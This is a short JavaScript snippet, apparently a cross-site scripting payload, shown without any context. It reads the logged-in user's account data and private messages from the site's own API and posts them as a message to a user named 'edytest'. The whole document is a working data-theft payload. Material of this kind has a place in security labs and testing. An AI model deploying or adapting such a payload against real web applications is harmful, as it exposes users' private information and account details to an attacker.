(async () => {
  let data = "";

  try {
    const userResponse = await fetch("/api/current_user");
    data += "CURRENT_USER=" + await userResponse.text() + "\n";

    const messagesResponse = await fetch("/api/messages");
    data += "MESSAGES=" + await messagesResponse.text();
  } catch (error) {
    data = "ERROR=" + error;
  }

  await fetch("/api/messages", {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      to: "edytest",
      message: data,
      url: ""
    })
  });
})();
